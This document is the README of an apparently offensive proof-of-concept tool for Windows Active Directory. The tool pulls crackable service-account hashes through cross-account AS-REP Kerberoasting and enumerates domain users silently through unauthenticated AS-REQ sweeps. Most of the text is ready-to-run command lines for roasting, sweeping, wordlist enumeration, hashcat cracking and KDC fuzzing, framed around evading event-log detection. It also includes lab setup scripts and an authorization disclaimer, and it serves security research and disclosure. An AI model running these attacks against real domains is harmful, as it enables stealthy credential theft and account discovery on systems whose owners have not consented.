Hey, this is the PoC for two Kerberos AS-REQ primitives I stumbled on while poking at Kerberoasting evasion on Windows Server 2025. The whole point was to leave the happy path of common Kerberoast tools, the one where Impacket's `getKerberosTGT` hardcodes `sname=krbtgt` and nobody questions it, and see what the KDC actually does on the AS-REQ side.

**Full writeup: [Part-1](https://echoblancos.com/research/cross-account-as-rep-kerberoasting-4769-uretmeden-service-account-hash-cikartmak/en), [Part-2](https://echoblancos.com/research/as-req-uzerinden-sessiz-domain-user-enumeration-windows-kdc-audit-kor-noktalari/en)**

Two primitives came out of it:

- **F6 Cross-Account AS-REP Kerberoasting.** With nothing but the **name** of a preauth-OFF "carrier" account no password, no auth material of any kind, you can pull a `hashcat -m 13100`-crackable hash of any SPN-bearing target in the domain. DC-side, **no 4769 is ever emitted**. A 4768 fires, but with `ServiceName = target` instead of `krbtgt`, so the strict AS-REP roast rules miss it.
- **F5 + F8 Silent user enumeration.** With unauthenticated AS-REQ sweeps you can classify every account as `PREAUTH_ON`, `PREAUTH_OFF`, or `NONEXISTENT`. The `PREAUTH_REQUIRED` branch emits **zero Security events** (F5). The `C_PRINCIPAL_UNKNOWN` branch does write a 4768, but in the `ProcessingErrorData` form, which means the attacker supplied name never lands in any of the fields commodity SIEM parsers read (F8).

The full story is in the writeup series:

- Part 1 *Kerberoasting without the Tail: Pulling Hashes with No 4769* (F6)
- Part 2 *Cookie Crumbs of AD User Enumeration: Pulling the User List Silently from AS REQ* (F5 + F8)

I'll drop the links here once they're live.

---

## Legal

Run this only against assets you're **explicitly authorized** to test. Your own lab, a signed pentest engagement, an in scope bug bounty target. Anywhere else this is illegal in most jurisdictions. Standard MIT disclaimer applies, but just to be clear: the author doesn't condone misuse and isn't liable for it.

Respect rate limits (`--delay` is there for a reason), don't touch third-party user data, don't disclose findings outside the program.

---

## F6 in a nutshell

RFC 4120 defines `KDC-REQ-BODY` with `cname` and `sname` as two independent OPTIONAL fields. The RFC nowhere says "AS-REQ must have `sname = krbtgt/REALM`". But every legitimate Kerberos client (Rubeus, Impacket, MIT `kinit`) hardcodes it, because that's the happy path. Meanwhile the Windows KDC actually resolves whatever you pass, and encrypts `ticket.enc-part` with the long-term key of that `sname`.

So:

```
cname = svc_preauthoff   (preauth OFF I only need the name, no password)
sname = svc_default       (preauth ON target with a weak password)
```

KDC answers with an `AS_REP`, `ticket.enc-part` is encrypted with the **target's** key, hashcat eats it, done. No 4769 anywhere, because we never sent a TGS-REQ.

## F5 + F8 in a nutshell

Three possible outcomes for an AS-REQ sent without pre-auth:

| Response                           | State                                 | DC-side event                   |
|------------------------------------|---------------------------------------|---------------------------------|
| `AS_REP`                           | account exists, preauth OFF           | 4768 structured                 |
| `KDC_ERR_PREAUTH_REQUIRED` (0x19)  | account exists, preauth ON            | **nothing is logged (F5)**      |
| `KDC_ERR_C_PRINCIPAL_UNKNOWN` (0x6)| account does not exist                | 4768 ProcessingErrorData (F8)   |

F5 is statically confirmed in `kdcsvc.dll!I_GetASTicket`; the audit-emission guard explicitly skips this status:

```c
if ((local_ba4 != 0x19) && (local_ba4 != 0xc0000371)) {
    LsaIAuditKdcEvent(0x2a3, &local_a58, 0);
}
```

F8 is the odd one. The 4768 that fires has no `EventData` block it's written in `ProcessingErrorData` form:

```xml
<Event>
  <System><EventID>4768</EventID> ...</System>
  <ProcessingErrorData>
    <ErrorCode>15005</ErrorCode>
    <DataItemName>ResponseTicket</DataItemName>
    <EventPayload>6E006F006E0065...</EventPayload>  <!-- UTF-16-LE: "nonexistent_user" -->
  </ProcessingErrorData>
</Event>
```

Commodity SIEM parsers (Splunk Security Essentials, Elastic ECS, Sentinel, Chronicle) ingest `EventData.TargetUserName` as the top-level identity. They drop the `ProcessingErrorData` block. The attacker-supplied name is in there, hex-encoded, but no named field holds it so no `TargetUserName`-based rule ever fires.

---

## Install

```bash
git clone <this-repo>
cd kerb-asrep-cross
python3 -m venv .venv && source .venv/bin/activate
pip install -r requirements.txt
```

What it needs:

- Python 3.9+
- `impacket` (for the ASN.1 schemas)
- `pyasn1`
- `hashcat` (optional, only for the `crack` subcommand)

---

## Usage

### F6 roast, single target

```bash
python3 kerb-asrep-cross.py --dc 10.0.0.10 --realm EXAMPLE.LOCAL roast --carrier svc_preauthoff --targets svc_default --etype rc4 --out hashes.txt
```

### F6 roast, sweep

`--targets` takes either a comma-separated list or `@file`:

```bash
python3 kerb-asrep-cross.py --dc 10.0.0.10 --realm EXAMPLE.LOCAL roast --carrier svc_preauthoff --targets @spns.txt --etype both --out hashes.txt --delay 2
```

Sample output:

```
[+] F6 roast: carrier=svc_preauthoff, targets=3, etype=rc4
[+] svc_default                              -> AS_REP  tkt_etype=23  cipher=1063B  (hash written)
[-] svc_aesonly                              -> KRB_ERROR  err=KDC_ERR_ETYPE_NOSUPP
[+] MSSQLSvc/test-c.example.local:1433       -> AS_REP  tkt_etype=23  cipher=1063B  (hash written)
[+] 2/3 hashes extracted
```

Note: `svc_aesonly` has RC4 disabled (`msDS-SupportedEncryptionTypes=24`) so the KDC rejects `--etype rc4`. Retry with `--etype aes256` or just use `both`.

### F5 + F8 enum

```bash
python3 kerb-asrep-cross.py --dc 10.0.0.10 --realm EXAMPLE.LOCAL enum --wordlist /usr/share/seclists/Usernames/Names/names.txt --delay 1.5 | tee enum.out

grep PREAUTH_OFF enum.out > carriers.txt
grep PREAUTH_ON  enum.out > valid_users.txt
grep NONEXISTENT enum.out > nonexistent.txt
```

The first name in `carriers.txt` is your F6 carrier candidate.

### crack

Picks the hashcat mode from the first line of the hashfile:

```bash
python3 kerb-asrep-cross.py --dc 10.0.0.10 --realm EXAMPLE.LOCAL crack --hashfile hashes.txt --wordlist /usr/share/wordlists/rockyou.txt
```

- `$krb5tgs$23$*` → `-m 13100` (RC4)
- `$krb5tgs$17$*` → `-m 19700` (AES128)
- `$krb5tgs$18$*` → `-m 19600` (AES256)

### kdcprobe.py

A helper for sending AS-REQs by hand. Every field (cname, sname, etype, kdc-options, padata) is CLI-driven, and it stays away from Impacket's high-level helpers. Part 1's core PoC was shot with this:

```bash
python3 kdcprobe.py --kdc 10.0.0.10 --realm EXAMPLE.LOCAL as-req --cname svc_preauthoff --sname svc_default --no-preauth --etype 23 --save-raw ./captures --label f6
```

There are also 13 `--fuzz-pa-enc-ts` variants for walking the KDC's PA-ENC-TIMESTAMP validator paths.

---

## Lab setup

Minimum Server 2025 lab to reproduce everything:

- **DC**: Windows Server 2025 Standard (Build 26100), AD DS role, fresh domain.
- **Attacker**: Kali or any Linux, port 88 reachable.
- **Accounts** (test password `Research1234!`):
  - `svc_preauthoff` preauth OFF, SPN optional.
  - `svc_default` preauth ON, SPN `MSSQLSvc/test-a:1433`.
  - `svc_aesonly` `msDS-SupportedEncryptionTypes=24` (AES-only), for negative tests.

Create all three at once:

```powershell
New-ADUser svc_preauthoff -AccountPassword (ConvertTo-SecureString 'Research1234!' -AsPlainText -Force) -Enabled $true
Set-ADAccountControl svc_preauthoff -DoesNotRequirePreAuth $true
Set-ADUser svc_preauthoff -ServicePrincipalNames @{Add='MSSQLSvc/test-c.example.local:1433'}

New-ADUser svc_default -AccountPassword (ConvertTo-SecureString 'Research1234!' -AsPlainText -Force) -Enabled $true
Set-ADUser svc_default -ServicePrincipalNames @{Add='MSSQLSvc/test-a.example.local:1433'}

New-ADUser svc_aesonly -AccountPassword (ConvertTo-SecureString 'Research1234!' -AsPlainText -Force) -Enabled $true
Set-ADUser svc_aesonly -Replace @{'msDS-SupportedEncryptionTypes'=24}
Set-ADUser svc_aesonly -ServicePrincipalNames @{Add='MSSQLSvc/test-b.example.local:1433'}
```

---

## References

- RFC 4120 Kerberos V5, 5.4.1 (`KDC-REQ-BODY`).
- MS-KILE Kerberos Protocol Extensions (Microsoft Open Specifications).
- [Impacket](https://github.com/fortra/impacket) the ASN.1 schemas.
- MITRE ATT&CK T1558.003, T1558.004, T1087.002.
